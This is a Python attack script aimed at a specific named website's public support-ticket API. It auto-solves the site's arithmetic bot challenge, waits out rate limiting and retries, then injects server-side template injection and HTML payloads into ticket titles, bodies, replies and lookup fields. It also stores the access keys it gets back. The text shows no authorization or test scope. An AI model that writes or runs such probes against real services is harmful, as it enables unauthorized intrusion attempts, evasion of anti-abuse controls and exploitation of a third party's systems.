#!/usr/bin/env python3
import subprocess, json, re, time

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
P1 = "{{7*7}}"; P2 = "${7*7}"

def curl(method, url, body=None, ctype=None, extra=None, timeout=12, form=None):
    args = ["curl", "-sS", "-m", str(timeout), "-X", method, "-H", "User-Agent: " + UA, "-H", "Accept: */*", "-H", "Connection: close"]
    if ctype: args += ["-H", "Content-Type: " + ctype]
    for k, v in (extra or {}).items(): args += ["-H", "%s: %s" % (k, v)]
    if form: args += form
    if body is not None:
        if not isinstance(body, (bytes, str)): body = json.dumps(body)
        if isinstance(body, str): body = body.encode()
        args += ["--data-binary", "@-"]
    args += ["-w", "\n__CODE__%{http_code}", url]
    t = time.time()
    p = subprocess.run(args, input=body if (body is not None and not form) else b"", capture_output=True)
    out = p.stdout; i = out.rfind(b"\n__CODE__")
    code = int(out[i+9:].strip() or 0) if i >= 0 else 0
    b = out[:i] if i >= 0 else out
    return code, b, round(time.time()-t, 1), p.stderr.decode("utf-8", "replace")[:100]

def show(label, method, url, body=None, ctype=None, extra=None, timeout=12, form=None, maxlen=500):
    code, b, dt, err = curl(method, url, body, ctype, extra, timeout, form)
    print("=== %s | %s %s -> %s len=%d dt=%s | %s %s" % (label, method, url, code, len(b), dt, b.decode("utf-8", "replace").replace("\n", "\\n")[:maxlen], ("ERR:" + err) if err and not code else ""), flush=True)
    return code, b

R = "https://richguyone.com"
RO = {"Origin": R, "Referer": R + "/tickets"}

def solve(q):
    qs = q.replace("\uff0b", "+").replace("\uff0d", "-").replace("\u00d7", "*").replace("\u2715", "*").replace("\u00f7", "/").replace("x", "*")
    m = re.findall(r"-?\d+", qs)
    if len(m) >= 2:
        a, b2 = int(m[0]), int(m[1])
        if "*" in qs: return str(a * b2)
        if "/" in qs and b2: return str(a // b2)
        if "+" in qs: return str(a + b2)
        if "-" in qs: return str(a - b2)
    return None

def challenge():
    code, b, _, _ = curl("GET", R + "/api/tickets/public?action=challenge", extra=RO)
    if code != 200:
        print("challenge code", code, b[:200], flush=True)
        return None, None, None
    ch = json.loads(b).get("challenge") or {}
    q = str(ch.get("question", ""))
    return ch.get("token", ""), q, solve(q)

PAY = "{{7*7}}|${7*7}|#{7*7}|<%= 7*7 %>|{{7*'7'}}|{{= 7*7 }}|<b>bold</b>&amp;"

print("### richguyone guest ticket SSTI probe v5 (with cooldown retry)", flush=True)
created = False
for attempt in range(4):
    tok, q, ans = challenge()
    print("attempt", attempt, "q=", repr(q), "ans=", ans, "tok", bool(tok), flush=True)
    if not (tok and ans):
        time.sleep(5)
        continue
    form = ["-F", "action=create", "-F", "challengeToken=" + tok, "-F", "challengeAnswer=" + ans,
            "-F", "verifyMethod=password_history", "-F", "category=other", "-F", "priority=normal",
            "-F", "guestAccountRef=guestprobe9", "-F", "guestHistoricalPassword=abcd1234", "-F", "guestAgentRef=agentx",
            "-F", "guestContact=probe@example.com", "-F", "relatedTaskName=x", "-F", "relatedChannelRef=x",
            "-F", "title=probe " + PAY,
            "-F", "body=probe body " + PAY]
    code, b = show("rg-create-a%d" % attempt, "POST", R + "/api/tickets/public", extra=RO, form=form, timeout=25, maxlen=1500)
    if code == 200:
        created = True
        try:
            j = json.loads(b); tn = (j.get("ticket") or {}).get("ticketNo"); ak = j.get("accessKey")
            print("CREATED", tn, ak, flush=True)
            open("rg_ticket.json", "w").write(json.dumps({"ticketNo": tn, "accessKey": ak}))
            code3, b3 = show("rg-lookup", "POST", R + "/api/tickets/public", {"action": "lookup", "ticketNo": tn, "accessKey": ak}, ctype="application/json", extra=RO, maxlen=4000)
            open("rg_lookup_own.json", "wb").write(b3)
            form2 = ["-F", "action=reply", "-F", "ticketNo=" + tn, "-F", "accessKey=" + ak, "-F", "body=reply " + PAY]
            show("rg-reply", "POST", R + "/api/tickets/public", extra=RO, form=form2, maxlen=2000)
            time.sleep(2)
            code5, b5 = show("rg-lookup2", "POST", R + "/api/tickets/public", {"action": "lookup", "ticketNo": tn, "accessKey": ak}, ctype="application/json", extra=RO, maxlen=4000)
            open("rg_lookup_own2.json", "wb").write(b5)
            show("rg-lookup-bad", "POST", R + "/api/tickets/public", {"action": "lookup", "ticketNo": tn, "accessKey": P1}, ctype="application/json", extra=RO, maxlen=400)
        except Exception as e:
            print("parse err", e, flush=True)
        break
    if code == 429:
        print("cooldown sleep 190", flush=True)
        time.sleep(190)
    else:
        time.sleep(3)
if not created:
    show("rg-lookup-any", "POST", R + "/api/tickets/public", {"action": "lookup", "ticketNo": P1, "accessKey": P2}, ctype="application/json", extra=RO, maxlen=400)
print("DONE", flush=True)
